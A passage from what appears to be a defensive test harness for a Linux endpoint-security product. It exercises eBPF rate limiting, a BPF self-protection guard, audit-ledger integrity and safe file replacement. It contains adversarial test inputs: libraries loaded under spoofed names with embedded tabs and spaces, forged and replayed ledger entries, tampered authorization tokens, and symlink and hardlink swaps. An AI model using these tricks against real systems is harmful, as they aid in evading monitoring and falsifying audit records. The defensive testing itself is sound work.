            rel = str(fp.relative_to(REPO_ROOT))
            if "/tests/" in rel or fp.name.startswith("test_") or fp.name == "tests.rs":
                continue
            txt = fp.read_text(encoding="utf-8", errors="ignore")
            for lineno, line in enumerate(txt.splitlines(), 1):
                if uid_lt_60k_re.search(line):
                    residual_hits.append(f"{rel}:{lineno}:{line.strip()}")

    install_sh_lines = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8").splitlines()
    shell_496_ok = any("UID 1000-65533" in ln for ln in install_sh_lines[485:505]) and not any(
        "UID 1000-59999" in ln for ln in install_sh_lines
    )

    shared["rc16"] = {
        "inst_acc": inst_acc,
        "inst_rej": inst_rej,
        "guard_acc": guard_acc,
        "guard_rej": guard_rej,
        "residual_hits": residual_hits,
        "shell_496_ok": shell_496_ok,
    }

    # RC-11 regression: 5 consecutive create_honey_canaries() runs
    import hearthshell_detonate as hd

    hosts: list[str] = []
    guids: list[str] = []
    times_used: list[int] = []
    v4_re = re.compile(r"^\{[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}\}$")
    valid_v4 = True
    for _ in range(5):
        spec = hd.create_honey_canaries()
        files = spec.guest_files()
        ff_raw = next(v for k, v in files.items() if k.endswith("/logins.json"))
        login = json.loads(ff_raw)["logins"][0]
        hosts.append(str(login["hostname"]))
        g = str(login["guid"])
        guids.append(g)
        times_used.append(int(login["timesUsed"]))
        if not v4_re.fullmatch(g):
            valid_v4 = False
        else:
            u = uuid.UUID(g.strip("{}"))
            if u.version != 4 or u.variant != uuid.RFC_4122:
                valid_v4 = False
    shared["rc11_ok"] = (
        len(set(hosts)) == 5
        and len(set(guids)) == 5
        and valid_v4
        and len(set(times_used)) >= 2
        and all(h != "https://git.internal.local" for h in hosts)
    )

    # RC-03 regression: STATE_SECRET_COMPONENT=0x103 across labels.rs & both gate.bpf.c
    labels_txt = (HEARTH_ROOT / "core/crates/hearth-bpf/src/labels.rs").read_text(encoding="utf-8")
    gate_core_txt = (HEARTH_ROOT / "core/bpf/gate.bpf.c").read_text(encoding="utf-8")
    gate_lsm_txt = (HEARTH_ROOT / "confinement/lsm/gate.bpf.c").read_text(encoding="utf-8")
    shared["rc03_ok"] = (
        "0x103" in labels_txt
        and "STATE_SECRET_COMPONENT" in gate_core_txt
        and "STATE_SECRET_COMPONENT" in gate_lsm_txt
    )

    # RC-10 shipping parity across .deb, portable, and build-setup.py
    import portable
    import setup_core as sc

    qs_bytes = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_bytes()
    spec_bs = importlib.util.spec_from_file_location("build_setup_r5", HEARTH_ROOT / "packaging/build-setup.py")
    assert spec_bs and spec_bs.loader
    build_setup = importlib.util.module_from_spec(spec_bs)
    spec_bs.loader.exec_module(build_setup)
    shared["rc10_manifests_ok"] = (
        any("90-hearthav-quiet-shield.conf" in str(k) for k in guard.SOURCES)
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in portable.sources())
        and any("90-hearthav-quiet-shield.conf" in str(x) for x in build_setup.desktop_sources())
        and sc.quiet_shield_sysctl_bytes() == qs_bytes
    )

    shared["host_userns"] = run_host_linux_userns_bind_mount_probes()
    return shared


# ---------------------------------------------------------------------------
# Modality 2: Host C11 Harnesses (Real 3-arg sensor.bpf.c & self.bpf.c)
# ---------------------------------------------------------------------------
def _extract_c_block(path: Path, start_marker: str, end_marker: str) -> str:
    text = path.read_text(encoding="utf-8")
    s = text.index(start_marker)
    e = text.index(end_marker, s)
    return text[s:e]


def run_host_c11_probes() -> dict[str, Any]:
    shared: dict[str, Any] = {}
    with tempfile.TemporaryDirectory(prefix="l5r5_c11_") as td:
        td_path = Path(td)

        sensor_path = HEARTH_ROOT / "core/bpf/sensor.bpf.c"
        sensor_sat_block = _extract_c_block(
            sensor_path, "static __noinline void emit_saturation", "// The process cache is advisory."
        )
        sensor_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <linux/types.h>
#undef __always_inline
#define __always_inline inline __attribute__((always_inline))
#define __noinline __attribute__((noinline))
#define BPF_ANY 0
#define HEARTH_USER_UID_MIN 1000U
#define HEARTH_USER_UID_MAX_EXCL 65534U
#define RATE_FILE 1
#define RATE_SENSITIVE_FILE 4
#define LOSS 14
#define TELEMETRY_SATURATION 2
struct process_key {{ __u64 start; __u32 pid; __u32 pad; }};
struct proc_lineage {{ __u64 root; __u32 uid; }};
struct rate_bucket {{ __u64 win_ts; __u32 count; __u32 suppressed; __u32 notified; __u32 pad; }};
struct rate_key {{ __u64 start; __u32 pid; __u32 bucket; }};
struct uid_rate_key {{ __u32 uid; __u32 bucket; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; struct task_struct *real_parent; __u32 tgid; }};
struct frame {{ __u64 ts, start, pstart, cgroup, ino, dev; __u32 pid, ppid, uid, kind, reason; }};
static __u32 g_uid = 1000;
static __u64 g_now = 12000000000ULL;
static __u64 g_cur_ino = 0;
static struct leader_s g_leader;
static struct task_struct g_task = {{ .group_leader = &g_leader, .real_parent = &g_task, .tgid = 100 }};
static struct frame g_last_sat;
static int g_sat_count = 0;
static int rb_priority, telemetry_rate, uid_telemetry_rate, proc_lineage_map;
static struct {{ struct rate_key k; struct rate_bucket v; int used; }} tmap[256];
static struct {{ struct uid_rate_key k; struct rate_bucket v; int used; }} umap[32];
static __u64 bpf_get_current_uid_gid(void) {{ return g_uid; }}
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_ns(void) {{ return g_now; }}
static void process(struct frame *e, __u32 kind, struct task_struct *t, struct task_struct *p) {{
    (void)p; e->kind = kind; e->pid = t->tgid; e->start = t->group_leader->start_boottime; e->ino = g_cur_ino; e->dev = 9;
}}
static long bpf_ringbuf_output(void *rb, const void *data, __u64 size, __u64 flags) {{
    (void)rb; (void)flags;
    if (size == sizeof(struct frame)) {{ memcpy(&g_last_sat, data, sizeof(struct frame)); g_sat_count++; }}
    return 0;
}}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &proc_lineage_map) return NULL;
    if (map == &telemetry_rate) {{
        const struct rate_key *rk = key;
        for (int i = 0; i < 256; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 32; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket) return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 256; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
        return -1;
    }}
    for (int i = 0; i < 32; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}
{sensor_sat_block}
int main(void) {{
    int atk = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 4100 + p; g_leader.start_boottime = 3100 + p; g_cur_ino = 0xCC000ULL + p;
        for (int j = 0; j < n; j++) atk += telemetry_allow(RATE_FILE, 64);
    }}
    g_task.tgid = 9995; g_leader.start_boottime = 9995; g_cur_ino = 0xCAFE0005ULL;
    int vic = telemetry_allow(RATE_FILE, 64);
    struct frame sat1 = g_last_sat;
    int sat1_cnt = g_sat_count;

    memset(tmap, 0, sizeof(tmap)); memset(umap, 0, sizeof(umap));
    memset(&g_last_sat, 0, sizeof(g_last_sat)); g_sat_count = 0;
    int sens_admitted = 0;
    for (int p = 0; p < 16; p++) {{
        g_task.tgid = 7100 + p; g_leader.start_boottime = 7100 + p; g_cur_ino = 0x77000ULL + p;
        for (int j = 0; j < 64; j++) sens_admitted += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    int sat_1024 = g_sat_count;
    int sens_over = 0;
    for (int p = 16; p < 20; p++) {{
        g_task.tgid = 7100 + p; g_leader.start_boottime = 7100 + p; g_cur_ino = 0x77000ULL + p;
        for (int j = 0; j < 64; j++) sens_over += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    struct frame sat2 = g_last_sat;
    int ok = (atk == 256 && vic == 0 && sat1_cnt == 1 && sat1.ino == 0 && sat1.pid == 0 && sat1.start == 0
              && sens_admitted == 1024 && sat_1024 == 0 && sens_over == 0 && g_sat_count == 1 && sat2.ino == 0 && sat2.pid == 0);
    printf("{{\\"ok\\":%d,\\"atk\\":%d,\\"vic\\":%d,\\"sat1_ino\\":%llu,\\"sat1_pid\\":%u,\\"sens\\":%d,\\"over\\":%d}}\\n",
           ok, atk, vic, (unsigned long long)sat1.ino, sat1.pid, sens_admitted, sens_over);
    return 0;
}}
"""
        s_src = td_path / "r5_sensor.c"
        s_bin = td_path / "r5_sensor"
        s_src.write_text(sensor_c, encoding="utf-8")
        cc = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(s_src), "-o", str(s_bin)], capture_output=True, text=True)
        if cc.returncode != 0:
            raise RuntimeError(f"sensor C11 compile failed:\n{cc.stderr}")
        shared["sensor_c11"] = json.loads(subprocess.check_output([str(s_bin)], text=True).strip())

        self_path = HEARTH_ROOT / "core/bpf/self.bpf.c"
        self_guard_block = _extract_c_block(
            self_path, "static __always_inline int self_guard_active", "// Compare only administrator-selected"
        )
        self_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define BPF_PROG_LOAD 5
#define BPF_OBJ_GET 7
#define BPF_PROG_ATTACH 8
#define BPF_PROG_DETACH 9
#define BPF_PROG_GET_FD_BY_ID 13
#define BPF_MAP_GET_FD_BY_ID 14
#define BPF_LINK_UPDATE 29
#define BPF_LINK_GET_FD_BY_ID 30
#define BPF_LINK_DETACH 34
enum {{
    BPF_PROG_TYPE_SOCKET_FILTER = 1, BPF_PROG_TYPE_KPROBE = 2, BPF_PROG_TYPE_SCHED_CLS = 3,
    BPF_PROG_TYPE_SCHED_ACT = 4, BPF_PROG_TYPE_TRACEPOINT = 5, BPF_PROG_TYPE_XDP = 6,
    BPF_PROG_TYPE_PERF_EVENT = 7, BPF_PROG_TYPE_CGROUP_SKB = 8, BPF_PROG_TYPE_CGROUP_SOCK = 9,
    BPF_PROG_TYPE_LWT_IN = 10, BPF_PROG_TYPE_LWT_OUT = 11, BPF_PROG_TYPE_LWT_XMIT = 12,
    BPF_PROG_TYPE_SOCK_OPS = 13, BPF_PROG_TYPE_SK_SKB = 14, BPF_PROG_TYPE_CGROUP_DEVICE = 15,
    BPF_PROG_TYPE_SK_MSG = 16, BPF_PROG_TYPE_RAW_TRACEPOINT = 17, BPF_PROG_TYPE_CGROUP_SOCK_ADDR = 18,
    BPF_PROG_TYPE_LWT_SEG6LOCAL = 19, BPF_PROG_TYPE_CGROUP_SYSCTL = 23, BPF_PROG_TYPE_RAW_TRACEPOINT_WRITABLE = 24,
    BPF_PROG_TYPE_CGROUP_SOCKOPT = 25, BPF_PROG_TYPE_TRACING = 26, BPF_PROG_TYPE_EXT = 28,
    BPF_PROG_TYPE_LSM = 29, BPF_PROG_TYPE_SYSCALL = 31
}};
#define MODULE 10
#define WRITE 11
#define SELF_DEFENSE 2
#define BPF_ACTIVITY 8
struct self_cfg {{ __u32 mode; __u32 daemon; __u64 start; __u64 until; }};
struct protected_key {{ __u32 kind, id; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};
union bpf_attr {{ __u32 prog_type; __u32 map_id; __u32 link_id; __u32 prog_id; }};
struct frame {{ __u32 kind, reason; }};
static struct self_cfg g_cfg = {{ .mode = 1, .daemon = 777, .start = 777000ULL, .until = 0 }};
static struct leader_s g_leader = {{ .start_boottime = 999000ULL }};
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 999 }};
static int self_protect_cfg, protected_bpf_objs;
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_boot_ns(void) {{ return 6000000ULL; }}
static int matches_daemon(__u32 d, __u64 s, __u32 tgid, __u64 ts) {{ return d && tgid == d && ts == s; }}
static int daemon_task(struct task_struct *t) {{ return matches_daemon(g_cfg.daemon, g_cfg.start, t->tgid, t->group_leader->start_boottime); }}
static int is_cgroup_bpf_prog(__u32 p) {{
    return p == BPF_PROG_TYPE_CGROUP_SKB || p == BPF_PROG_TYPE_CGROUP_SOCK ||
           p == BPF_PROG_TYPE_CGROUP_DEVICE || p == BPF_PROG_TYPE_CGROUP_SOCK_ADDR ||
           p == BPF_PROG_TYPE_CGROUP_SYSCTL || p == BPF_PROG_TYPE_CGROUP_SOCKOPT;
}}
static void current(struct frame *e, __u32 k) {{ e->kind = k; }}
static void emit(struct frame *e) {{ (void)e; }}
static int refuse(__u32 k, __u32 r) {{ (void)k; (void)r; return -EPERM; }}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &self_protect_cfg) return &g_cfg;
    if (map == &protected_bpf_objs) {{
        const struct protected_key *pk = key;
        if ((pk->kind == 1 && pk->id == 62) || (pk->kind == 2 && pk->id == 63) || (pk->kind == 3 && pk->id == 64)) return &g_cfg;
    }}
    return NULL;
}}
{self_guard_block}
int main(void) {{
    union bpf_attr a;
    memset(&a, 0, sizeof(a));
    g_task.tgid = 4567; g_leader.start_boottime = 4567000ULL;
    a.map_id = 62;
    int blocked = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == -EPERM);
    a.link_id = 63;
    blocked += (guard_request(BPF_LINK_UPDATE, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_LINK_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_ATTACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_OBJ_GET, &a, 0) == -EPERM);
    a.prog_type = BPF_PROG_TYPE_SYSCALL;
    blocked += (guard_request(BPF_PROG_LOAD, &a, 0) == -EPERM);
    g_task.tgid = 1; g_leader.start_boottime = 1ULL;
    a.prog_type = BPF_PROG_TYPE_CGROUP_SKB;
    int pid1_ok = (guard_request(BPF_PROG_LOAD, &a, 0) == 0) && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    g_task.tgid = 777; g_leader.start_boottime = 777000ULL;
    a.map_id = 62;
    int d_ok = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == 0);
    a.link_id = 63;
    d_ok = d_ok && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    printf("{{\\"blocked\\":%d,\\"pid1_ok\\":%d,\\"daemon_ok\\":%d}}\\n", blocked, pid1_ok, d_ok);
    return 0;
}}
"""
        sb_src = td_path / "r5_self.c"
        sb_bin = td_path / "r5_self"
        sb_src.write_text(self_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sb_src), "-o", str(sb_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"self C11 compile failed:\n{cc2.stderr}")
        shared["self_c11"] = json.loads(subprocess.check_output([str(sb_bin)], text=True).strip())

    return shared


# ---------------------------------------------------------------------------
# Modality 3: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _append_ledger_row(db_path: Path, action: str, actor: str, body_dict: dict[str, Any], hi: Any) -> int:
    conn = sqlite3.connect(str(db_path))
    try:
        lseq, lhash = conn.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
        bjson = json.dumps(body_dict, sort_keys=True, separators=(",", ":"))
        at = time.time()
        nseq = int(lseq) + 1
        nhash = hi.AuditLedger._entry_hash(nseq, at, action, actor, bjson, str(lhash))
        conn.execute(
            "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?,?,?,?,?,?,?)",
            (nseq, at, action, actor, bjson, str(lhash), nhash),
        )
        conn.execute("UPDATE ledger_meta SET seq=?, head=? WHERE id=1", (nseq, nhash))
        conn.commit()
        return nseq
    finally:
        conn.close()


def run_kvm_worker() -> dict[str, Any]:
    _add_hearth_paths()
    out: dict[str, Any] = {}

    import hearth_immune as hi
    import hearth_immune_ipc as hipc
    import hearth_immune_persist as hpers
    import hearth_mesh
    import preferences as prefs
    import preferences_store as ps
    import setup_core as sc
    import setup_desktop as sd
    import setup_plan as sp

    # --- 1. L5R5-1A-01 & L5R5-1A-05 KVM halves: real ctypes.CDLL /proc/self/maps capture ---
    desktop_libs = ("libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so")
    with tempfile.TemporaryDirectory(prefix="l5r5_maps_") as td:
        desk_dir = Path(td) / ".local" / "share" / "hearthav-desktop"
        desk_dir.mkdir(parents=True)
        loaded_handles = []
        expected_inos: dict[str, int] = {}
        for lib_name in desktop_libs:
            dst = desk_dir / lib_name
            shutil.copy2(HEARTH_ROOT / "prebuilt" / lib_name, dst)
            os.chmod(dst, 0o644)
            expected_inos[lib_name] = int(os.lstat(dst).st_ino)
            loaded_handles.append(ctypes.CDLL(str(dst), use_errno=True))

        # Brand-new tab-separated, multi-space, and nested-space rogue libraries on Linux 6.8!
        rogue_tab = desk_dir / "libhi_core.so\tevil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", rogue_tab)
        os.chmod(rogue_tab, 0o666)
        loaded_handles.append(ctypes.CDLL(str(rogue_tab), use_errno=True))

        rogue_dbl = desk_dir / "libhi_core.so  evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", rogue_dbl)
        os.chmod(rogue_dbl, 0o666)
        loaded_handles.append(ctypes.CDLL(str(rogue_dbl), use_errno=True))

        rogue_sub = desk_dir / "libhi_core.so "
        rogue_sub.mkdir()
        rogue_nested = rogue_sub / "evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", rogue_nested)
        os.chmod(rogue_nested, 0o666)
        loaded_handles.append(ctypes.CDLL(str(rogue_nested), use_errno=True))

        raw_maps = Path("/proc/self/maps").read_text(encoding="utf-8", errors="ignore")
        benign_4_lines: list[str] = []
        benign_inos_match = True
        rogue_tab_lines: list[str] = []
        rogue_dbl_lines: list[str] = []
        rogue_nested_lines: list[str] = []
        for ln in raw_maps.splitlines():
            parts = ln.split(None, 5)
            if len(parts) < 6 or "x" not in parts[1]:
                continue
            if str(desk_dir) not in ln:
                continue
            norm = ln.replace(str(desk_dir), "__DESKTOP_DIR__")
            path_col = parts[5]
            if path_col.endswith("/libhi_core.so\tevil.so"):
                rogue_tab_lines.append(norm)
            elif path_col.endswith("/libhi_core.so  evil.so"):
                rogue_dbl_lines.append(norm)
            elif path_col.endswith("/libhi_core.so /evil.so"):
                rogue_nested_lines.append(norm)
            else:
                benign_4_lines.append(norm)
                leaf = Path(path_col).name
                if leaf in expected_inos and int(parts[4]) != expected_inos[leaf]:
                    benign_inos_match = False
        _ = loaded_handles

        out["_kvm_1a_maps"] = {
            "benign_4_lines": benign_4_lines,
            "loaded_all_4": all(any(ln.endswith("/" + n) for ln in benign_4_lines) for n in desktop_libs),
            "benign_inos_match": benign_inos_match,
            "rogue_tab_lines": rogue_tab_lines,
            "rogue_dbl_lines": rogue_dbl_lines,
            "rogue_nested_lines": rogue_nested_lines,
        }

    # --- 2. L5R5-1B-01: Full RC-19/RC-13/RC-04/RC-05 adversarial KVM suite ---
    with tempfile.TemporaryDirectory(prefix="l5r5_1b01_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_dir.mkdir()
        sys_dir.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        sleeper = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            eng1._incident_lineage["inc-r5-1"] = "lin-r5-alpha"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r5-1", lineage_id="lin-r5-alpha", pids=[sleeper.pid])
            tok1 = hipc.mint_thaw_token(key, "inc-r5-1", False, ttl_seconds=120)
            thaw1_ok = bool(eng1.thaw_incident("inc-r5-1", mark_false_positive=False, auth_token=tok1, require_auth=True))

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            row = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            conn.close()
            orig_seq = int(row[0])
            vb = json.loads(row[1])

            eng2.ml_sentinel.freeze_calibration()
            evs = eng2.sync_external_control()
            eng2_first_ok = (len(evs) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen"))

            eng2.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r5-e2dup-{time.time_ns()}", encoding="ascii")
            eng2_dup_rej = (len(eng2.sync_external_control()) == 0) and bool(eng2.ml_sentinel.telemetry_summary().get("frozen"))

            eng2.close()
            eng3 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng3.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r5-e3dup-{time.time_ns()}", encoding="ascii")
            eng3_dup_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            tamper_fp = dict(vb, mark_false_positive=True)
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_fp, hi)
            (sd_dir / "thaw.gen").write_text(f"r5-tfp-{time.time_ns()}", encoding="ascii")
            fp_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            tamper_lin = dict(vb, lineage_id="lin-r5-spoof")
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_lin, hi)
            (sd_dir / "thaw.gen").write_text(f"r5-tlin-{time.time_ns()}", encoding="ascii")
            lin_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            wrong_bid = "22222222-3333-4444-8555-666666666666"
            w_nonce = "b" * 32
            w_mac = hipc.compute_thaw_ledger_mac(key, wrong_bid, "inc-r5-1", w_nonce, mark_false_positive=False, lineage_id="lin-r5-alpha")
            tamper_bid = {
                "incident_id": "inc-r5-1",
                "lineage_id": "lin-r5-alpha",
                "mark_false_positive": False,
                "boot_id": wrong_bid,
                "thaw_nonce": w_nonce,
                "auth_mac": w_mac,
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_bid, hi)
            (sd_dir / "thaw.gen").write_text(f"r5-tbid-{time.time_ns()}", encoding="ascii")
            bid_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            eng3.ledger.add("immune_frozen", "immune", incident_id="inc-r5-cont", lineage_id="lin-r5-cont", pids=[sleeper.pid])
            _append_ledger_row(
                sd_dir / "ledger.db",
                "immune_thawed",
                "user",
                {"incident_id": "inc-r5-cont", "lineage_id": "lin-r5-cont", "mark_false_positive": False},
                hi,
            )
            still_c = eng3.ledger.find_incident_containment("inc-r5-cont", sign_key=key)
            unauth_cont_ok = still_c is not None and still_c.get("incident_id") == "inc-r5-cont"

            # Unsynced in-process restart-duplicate attack (seq_k -> seq_k+1)
            eng3.close()
            eng1._incident_lineage["inc-r5-2"] = "lin-r5-beta"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r5-2", lineage_id="lin-r5-beta", pids=[sleeper.pid])
            tok2 = hipc.mint_thaw_token(key, "inc-r5-2", False, ttl_seconds=120)
            thaw2_ok = bool(eng1.thaw_incident("inc-r5-2", mark_false_positive=False, auth_token=tok2, require_auth=True))
            eng1.close()

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            seq_k, raw_k = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            seq_k = int(seq_k)
            body_k = json.loads(raw_k)
            tnonce_k = body_k["thaw_nonce"]
            tbl = conn.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='consumed_thaw_nonces'").fetchone()
            nonce_absent_pre = True
            if tbl is not None:
                nonce_absent_pre = conn.execute(
                    "SELECT 1 FROM consumed_thaw_nonces WHERE nonce = ?", (tnonce_k,)
                ).fetchone() is None
            conn.close()

            seq_k1 = _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", body_k, hi)
            eng_rs = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng_rs._last_thaw_seq = seq_k
            eng_rs.ml_sentinel.freeze_calibration()
            (sd_dir / "thaw.gen").write_text(f"r5-rsdup-{time.time_ns()}", encoding="ascii")
            rs_res = eng_rs.sync_external_control()
            restart_dup_ok = thaw2_ok and nonce_absent_pre and (seq_k1 == seq_k + 1) and (len(rs_res) == 0) and bool(eng_rs.ml_sentinel.telemetry_summary().get("frozen"))

            # RC-04 regressions (TTL 3610s / -15s, undo auth + 0-strike, non-cgroup python3 -I peer)
            real_bid = hipc.read_boot_id() or "00000000-0000-0000-0000-000000000000"
            now_ns = hipc._boottime_ns()
            def _mk_tok(exp_ns: int, act: str = "thaw") -> dict[str, Any]:
                c = {"v": 1, "boot_id": real_bid, "incident_id": "inc-r5-reg", "false_positive": False, "nonce": "9" * 32, "exp_boot_ns": exp_ns, "action": act}
                m = _hmac.new(key, hi.canonical_json(c).encode("ascii"), hashlib.sha256).hexdigest()
                return {**c, "mac": m}

            rej_3610 = not hipc.verify_thaw_token(key, _mk_tok(now_ns + 3610 * 1_000_000_000), "inc-r5-reg", False, consume=False)
            rej_neg15 = not hipc.verify_thaw_token(key, _mk_tok(now_ns - 15 * 1_000_000_000), "inc-r5-reg", False, consume=False)
            rcpt_miss = eng_rs.undo_incident("inc-r5-reg", require_auth=True)
            rcpt_bad = eng_rs.undo_incident("inc-r5-reg", auth_token=_mk_tok(now_ns + 60 * 1_000_000_000, act="purge"), require_auth=True)
            utok = hipc.mint_thaw_token(key, "inc-r5-reg", True, ttl_seconds=60, action="undo")
            s_pre = len(eng_rs.circuit_breaker._fp_events)
            rcpt_0 = eng_rs.undo_incident("inc-r5-reg", auth_token=utok, require_auth=True)
            s_post = len(eng_rs.circuit_breaker._fp_events)

            sock_p = sd_dir / hipc.CONTROL_SOCK_NAME
            peer_res: list[bool] = []
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sock_p))
            os.chmod(sock_p, 0o600)
            srv.listen(4)
            srv.settimeout(5.0)
            def _acc_one() -> None:
                try:
                    c, _ = srv.accept()
                    try:
                        peer_res.append(hipc.is_verified_control_peer(c))
                        c.recv(1024)
                        c.send(b"ok")
                    finally:
                        c.close()
                finally:
                    srv.close()
            th = threading.Thread(target=_acc_one, daemon=True)
            th.start()
            cli_py = base / "r5_peer.py"
            cli_py.write_text(f"import socket; s=socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET); s.connect({str(sock_p)!r}); s.send(b'x'); s.recv(16); s.close()\n", encoding="utf-8")
            subprocess.run(["/usr/bin/python3", "-I", str(cli_py)], capture_output=True, timeout=10)
            th.join(timeout=5)
            non_cg_rej = (len(peer_res) == 1 and peer_res[0] is False)
            eng_rs.close()

            # RC-05 regressions (_replace_file_safe under 0555 RO parent)
            healer = hpers.PersistenceHealer(home_root=home_dir, sys_root=sys_dir, baseline_dir=sd_dir / "base", vault_dir=sd_dir / "vault")
            real_f = home_dir / "orig.rc"
            real_f.write_text("# r5 a\n", encoding="utf-8")
            sym_f = home_dir / "sym.rc"
            os.symlink(real_f, sym_f)
            hl_a = home_dir / "hl_a.rc"
            hl_a.write_text("# r5 b\n", encoding="utf-8")
            os.link(hl_a, home_dir / "hl_b.rc")
            toc_f = home_dir / "toc.rc"
            toc_f.write_text("# r5 c\n", encoding="utf-8")
            old_st = os.lstat(toc_f)
            toc_f.unlink()
            toc_f.write_text("# r5 c2\n", encoding="utf-8")
            os.chmod(home_dir, 0o555)
            try:
                def _fails(fn: Any) -> bool:
                    try:
                        fn()
                        return False
                    except Exception:
                        return True
                sym_rej = _fails(lambda: healer._replace_file_safe(sym_f, b"# x\n", mode=0o644))
                hl_rej = _fails(lambda: healer._replace_file_safe(hl_a, b"# x\n", mode=0o644))
                uid_rej = _fails(lambda: healer._replace_file_safe(Path("/etc/hosts"), b"# x\n", mode=0o644))
                toc_rej = _fails(lambda: healer._replace_file_safe(toc_f, b"# x\n", mode=0o644, expected_stat=old_st))
            finally:
                os.chmod(home_dir, 0o755)
        finally:
            sleeper.kill()
            sleeper.wait(timeout=5)

    cross_proc_ok = thaw1_ok and eng2_first_ok and eng2_dup_rej and eng3_dup_rej and fp_rej and lin_rej and bid_rej and unauth_cont_ok
